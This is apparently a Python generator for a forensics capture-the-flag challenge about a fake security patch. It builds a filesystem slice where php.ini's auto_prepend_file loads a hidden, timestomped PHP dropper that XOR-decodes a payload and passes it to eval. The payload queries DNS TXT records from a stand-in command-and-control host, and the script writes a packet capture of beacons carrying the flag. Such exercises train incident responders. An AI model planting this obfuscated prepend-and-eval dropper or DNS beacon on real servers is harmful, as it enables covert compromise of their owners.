#!/usr/bin/env python3
"""Generate all artifacts for Ticket #006 — patch-that-wasnt.

Produces in out_dir:
  host-fs-slice.tar      webroot + php config + triage dir (mtimes preserved,
                         the dropper's mtime is timestomped to look old)
  stat-dump.txt          dfir stat listing (mtime vs ctime mismatch clue)
  edge-cache-access.log  panel access log around the incident
  capture.pcap           DNS TXT beacon to the C2 (flag travels there)

Pure python: tarfile for the fs slice, a hand-rolled pcap/DNS writer for the
capture. Deterministic for any given dynamic flag.
"""
import argparse
import base64
import hashlib
import io
import os
import struct
import tarfile
from pathlib import Path

XOR_KEY = b"N1ghtF4ll"  # 9 bytes
C2 = "updater-sync.nightfall-hosting.example"
BEACON_ID = "_r"


def _resolve_flag(cli_flag: str | None = None) -> str:
    if cli_flag and cli_flag.strip():
        return cli_flag.strip()
    for var in ("FLAG", "ADWA_FLAG", "CHALLENGE_FLAG"):
        val = os.environ.get(var, "").strip()
        if val:
            return val
    return "AdwaCTF{patch-that-wasnt_local_dev_placeholder}"


def _derive_decoy(flag: str) -> str:
    prefix = flag.split("{", 1)[0] if "{" in flag else "AdwaCTF"
    return f"{prefix}{{decoy_nice_try_0a17}}"


def build_fs_slice(out_dir: Path, decoy: str) -> None:
    php_ini_clean = """[PHP]
engine = On
expose_php = Off
memory_limit = 256M
; --- october patch pending ---
"""
    php_ini_patch = """[PHP]
engine = On
expose_php = Off
memory_limit = 256M

; October 2026 security patch HB-2026-114 (ticket NFC-8897)
; re-enables the legacy localization fastpath for the panel
auto_prepend_file = /var/tmp/.wp-l10n-cache.php
"""
    www_conf = """[nightfall-panel]
user = www-data
listen = 9000
pm = dynamic
"""
    dropper_php = """<?php
// wp native l10n cache loader (legacy fastpath) -- HB-2026-114
// do not remove: the panel locale loader depends on this shim
$__k = 'N1ghtF4ll';
$__b = ' <<<XORBLOB>>> ';
$__o = '';
foreach (str_split(trim($__b), 2) as $__i => $__h) {
    $__o .= chr(hexdec($__h) ^ ord($__k[$__i % strlen($__k)]));
}
eval($__o);
"""
    stub = (
        "$__d = '" + C2 + "';"
        "$__q = '_r.' . $__d;"
        "$__r = gethostbyname($__q) === $__q ? true : dns_get_record($__q, DNS_TXT);"
        "$__t = is_array($__r) ? ($__r[0]['txt'] ?? '') : '';"
        "$__s = '[l10n-shim] session ' . substr($__t, 0, 2) . ' '"
        "        . substr($__t, 2, 4) . ' ' . substr($__t, 4);"
        "error_log($__s);"
    )

    enc = bytes(b ^ XOR_KEY[i % len(XOR_KEY)] for i, b in enumerate(stub.encode()))
    dropper_php = dropper_php.replace(" <<<XORBLOB>>> ", enc.hex())

    panel_index = """<?php
require __DIR__ . '/config.php';
// nightfall hosting customer panel -- v3.11.2
session_start();
$_SESSION['acme_csrf'] = bin2hex(random_bytes(16));
echo '<h1>Nightfall Hosting -- customer panel</h1>';
"""
    panel_conf = "<?php\n$DB_DSN='mysql:host=10.44.2.7;dbname=panel';\n"
    honeypot = decoy + "\n"

    def entry(tf, name, data, mtime, mode=0o644):
        info = tarfile.TarInfo(name)
        info.size = len(data)
        info.mtime = mtime
        info.mode = mode
        tf.addfile(info, io.BytesIO(data))

    sep = 1767139200  # 2026-01-01 00:00:00 UTC

    with tarfile.open(out_dir / "host-fs-slice.tar", "w") as tf:
        entry(tf, "etc/php/8.3/fpm/php.ini.bak-20261011", php_ini_clean.encode(), mtime=1767225600)
        entry(tf, "etc/php/8.3/fpm/pool.d/www.conf", www_conf.encode(), mtime=sep + 86400 * 40)
        entry(tf, "var/www/panel/index.php", panel_index.encode(), mtime=sep + 86400 * 40)
        entry(tf, "var/www/panel/config.php", panel_conf.encode(), mtime=sep + 86400 * 40)
        entry(tf, "etc/php/8.3/fpm/php.ini", php_ini_patch.encode(), mtime=1765670400)
        entry(tf, "var/tmp/.wp-l10n-cache.php", dropper_php.encode(), mtime=1704067200)
        entry(tf, "opt/triage/flag.txt", honeypot.encode(), mtime=1765516800)

    lines = [
        "# dfir stat snapshot -- web-prod-04 -- collected 2026-10-12 04:0xZ",
        "# format: path | size | mode | atime | mtime | ctime | owner",
        "etc/php/8.3/fpm/php.ini | 312 | 0644 | 2026-10-11 23:07:44 | "
        "2025-12-14 00:00:00 | 2026-10-11 23:58:12 | root",
        "var/tmp/.wp-l10n-cache.php | %d | 0644 | 2026-10-11 23:07:44 | "
        "2024-01-01 00:00:00 | 2026-10-11 23:58:20 | www-data" % len(dropper_php.encode()),
        "opt/triage/flag.txt | %d | 0644 | 2026-10-11 23:07:44 | "
        "2025-12-18 00:00:00 | 2026-10-12 00:12:04 | root" % len(honeypot.encode()),
        "etc/php/8.3/fpm/php.ini.bak-20261011 | 137 | 0644 | 2026-10-11 22:30:01 | "
        "2026-01-01 00:00:00 | 2026-10-11 22:30:01 | root",
        "var/www/panel/index.php | 262 | 0644 | 2026-10-11 23:07:44 | "
        "2026-02-10 00:00:00 | 2026-10-11 22:30:01 | root",
    ]
    (out_dir / "stat-dump.txt").write_text("\n".join(lines) + "\n", encoding="utf-8")

    access = []
    rows = [
        ("2026-10-11 23:58:12", "GET /panel/login.php HTTP/1.1", 200),
        ("2026-10-11 23:59:04", "POST /panel/login.php HTTP/1.1", 302),
        ("2026-10-12 00:00:01", "GET /panel/ HTTP/1.1", 200),
        ("2026-10-12 00:05:02", "GET /panel/invoices.php HTTP/1.1", 200),
        ("2026-10-12 00:12:04", "GET /panel/healthz HTTP/1.1", 200),
        ("2026-10-12 00:15:19", "GET /panel/locale.php?l=eu HTTP/1.1", 200),
        ("2026-10-12 00:16:44", "GET /panel/locale.php?l=eu HTTP/1.1", 200),
        ("2026-10-12 00:18:03", "GET /panel/locale.php?l=eu HTTP/1.1", 200),
        ("2026-10-12 00:41:37", "GET /panel/DWldGYw9l HTTP/1.1", 404),
        ("2026-10-12 00:41:39", "GET /panel/DWldGYw9l HTTP/1.1", 404),
    ]
    for ts, req, code in rows:
        digest = int(hashlib.sha256(ts.encode()).hexdigest()[:8], 16)
        access.append(
            f'10.44.9.{digest % 250 + 1} - - [{ts} +0000] "{req}" {code} {code} '
            f'"-" "agent/{(code + 7) % 97}"'
        )
    (out_dir / "edge-cache-access.log").write_text("\n".join(access) + "\n", encoding="utf-8")


def _b64_chunks(flag: str, n: int = 3) -> list[str]:
    b = base64.b64encode(flag.encode()).decode()
    size = (len(b) + n - 1) // n
    return [b[i * size:(i + 1) * size] for i in range(n)]


def _ip_csum(b: bytes) -> int:
    if len(b) % 2:
        b += b"\0"
    s = sum(struct.unpack("!%dH" % (len(b) // 2), b))
    s = (s >> 16) + (s & 0xffff)
    s += s >> 16
    return (~s) & 0xffff


def _eth(dst: str, src: str, payload: bytes) -> bytes:
    return (
        bytes.fromhex(dst.replace(":", ""))
        + bytes.fromhex(src.replace(":", ""))
        + b"\x08\x00"
        + payload
    )


def _packet_dns(
    rec: int,
    qname: str,
    qtype: int,
    answer_txt=None,
    an_ip=None,
    ts=(0, 0),
    src_mac="02:00:5e:11:22:33",
    dst_mac="02:00:5e:44:55:66",
) -> bytes:
    qenc = b"".join(bytes([len(l)]) + l.encode() for l in qname.split(".")) + b"\x00"

    def ans_header(rtype: int, rdata: bytes) -> bytes:
        return b"\xc0\x0c" + struct.pack("!HHIH", rtype, 1, 300, len(rdata)) + rdata

    if answer_txt:
        flags, qd, an = 0x8180, 1, 1
        rdata = b"".join(bytes([len(s)]) + s.encode() for s in answer_txt)
        answer = ans_header(16, rdata)
    elif an_ip is not None:
        flags, qd, an = 0x8180, 1, 1
        answer = ans_header(1, bytes(map(int, an_ip.split("."))))
    else:
        flags, qd, an = 0x0100, 1, 0
        answer = b""

    dns = (
        struct.pack("!HHHHHH", rec, flags, qd, an, 0, 0)
        + qenc
        + struct.pack("!HH", qtype, 1)
        + answer
    )
    udp_len = 8 + len(dns)
    udp = struct.pack("!HHHH", 53000 + rec % 20000, 53, udp_len, 0) + dns

    srcip = "10.44.1.1" if (answer_txt or an_ip is not None) else "10.44.1.4"
    dstip = "10.44.1.4" if (answer_txt or an_ip is not None) else "10.44.1.1"
    total_len = 20 + len(udp)
    ip = (
        struct.pack("!BBHHHBBH", 0x45, 0, total_len, rec, 0x4000, 63, 17, 0)
        + bytes(map(int, srcip.split(".")))
        + bytes(map(int, dstip.split(".")))
    )
    ip = ip[:10] + struct.pack("!H", _ip_csum(ip)) + ip[12:]
    frame = _eth(dst_mac, src_mac, ip + udp)
    return struct.pack("<IIII", ts[0], ts[1], len(frame), len(frame)) + frame


def build_pcap(out_dir: Path, chunks: list[str]) -> None:
    recs = []
    t0 = 1767217651 + 20  # 2026-10-12 ~04:15Z
    for i, dom in enumerate([
        "cdn.nightfall-hosting.example",
        "telemetry.nightfall-hosting.example",
        "docs.nightfall-hosting.example",
        "assets.nightfall-hosting.example",
    ]):
        recs.append(((t0 + i * 37 + 300, 0), dom, 1, None, "10.44.9.%d" % (2 + i)))

    t_base = t0 + 7200
    beacons = [
        ((t_base + j * 45, 0), f"{BEACON_ID}.{C2}", 16, chunk, None)
        for j, chunk in enumerate(chunks)
    ]
    with open(out_dir / "capture.pcap", "wb") as f:
        hdr = struct.pack("<IHHiIII", 0xa1b2c3d4, 2, 4, 0, 0, 65535, 1)
        f.write(hdr)
        for i, (ts, dom, qtype, txt, ipa) in enumerate(recs + beacons):
            rec_id = (i % 65535) + 1
            if txt:
                f.write(_packet_dns(rec_id, dom, qtype, answer_txt=[txt], ts=ts))
            elif ipa:
                f.write(_packet_dns(rec_id, dom, qtype, an_ip=ipa, ts=ts))


def generate_artifacts(out_dir: Path, flag: str) -> None:
    out_dir.mkdir(parents=True, exist_ok=True)
    decoy = _derive_decoy(flag)
    chunks = _b64_chunks(flag)
    assert base64.b64decode("".join(chunks)).decode() == flag
    build_fs_slice(out_dir, decoy)
    build_pcap(out_dir, chunks)


def main() -> None:
    ap = argparse.ArgumentParser()
    ap.add_argument("--out-dir", default=str(Path(__file__).resolve().parent.parent / "artifacts"))
    ap.add_argument("--flag", default=None)
    args = ap.parse_args()
    out_dir = Path(args.out_dir)
    flag = _resolve_flag(args.flag)
    generate_artifacts(out_dir, flag)
    print(f"[+] generated artifacts in {out_dir}")


if __name__ == "__main__":
    main()
